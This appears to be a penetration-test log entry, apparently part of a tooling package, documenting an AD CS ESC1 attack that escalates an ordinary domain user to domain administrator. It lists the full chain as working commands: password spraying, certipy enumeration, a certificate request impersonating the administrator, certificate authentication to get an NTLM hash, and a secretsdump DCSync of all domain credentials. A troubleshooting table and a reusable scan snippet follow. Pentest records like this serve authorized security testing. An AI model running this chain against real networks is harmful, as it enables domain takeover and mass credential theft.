# [2026-03] AD CS ESC1 certificate template abuse → domain admin

## Scenario category
Pentest / AD attack

## Target overview
Through an ESC1-vulnerable template on the AD CS certificate service, obtain a domain admin certificate as an ordinary domain user, then DCSync all credentials.

## Full execution chain

1. Obtain ordinary domain user credentials (via password spraying)
2. Enumerate AD CS configuration with certipy
   ```bash
   certipy find -u user@domain.local -p 'Password123' -dc-ip 10.0.0.1
   ```
3. Find the ESC1-vulnerable template (allows arbitrary SAN, requestable by low-privilege users)
4. Request a certificate as domain admin
   ```bash
   certipy req -u user@domain.local -p 'Password123' \
     -ca CORP-CA -template VulnTemplate \
     -upn administrator@domain.local -dc-ip 10.0.0.1
   ```
5. Authenticate with the certificate to obtain the NTLM hash
   ```bash
   certipy auth -pfx administrator.pfx -dc-ip 10.0.0.1
   ```
6. DCSync to dump all credentials
   ```bash
   secretsdump.py domain.local/administrator@10.0.0.1 -hashes :NTLM_HASH
   ```

## Pitfall log

| Problem | Cause | Fix | Time spent |
|------|------|---------|------|
| certipy find times out | LDAP connection blocked by firewall | Use the -ns parameter to specify DNS | 20min |
| Certificate request rejected | Template requires Manager Approval | Switch to another template without approval | 10min |
| auth fails with KDC_ERR_PADATA | DC time not synchronized | Sync time with ntpdate and retry | 5min |

## Toolchain findings
- certipy is the tool of choice for AD CS attacks, more convenient than Certify.exe (pure Python, runs directly on Kali)
- Ensure DNS resolution is correct, otherwise Kerberos authentication fails

## Key code/commands
See the execution chain above.

## Reusable patterns/script snippets
```bash
# One-shot AD CS quick check
certipy find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip "$DC" -stdout | grep -A5 "ESC"
```

## Improvement suggestions for this package
- certipy is already in the Kali bootstrap manifest ✓
- routing.md already has the "Certipy/AD CS" route ✓

## Evolution actions
- [x] No update needed (already covered)

## Environment info
- Kali 2026.1, certipy 4.8.2
- Target: Windows Server 2022, AD CS deployed
- Domain functional level: 2016
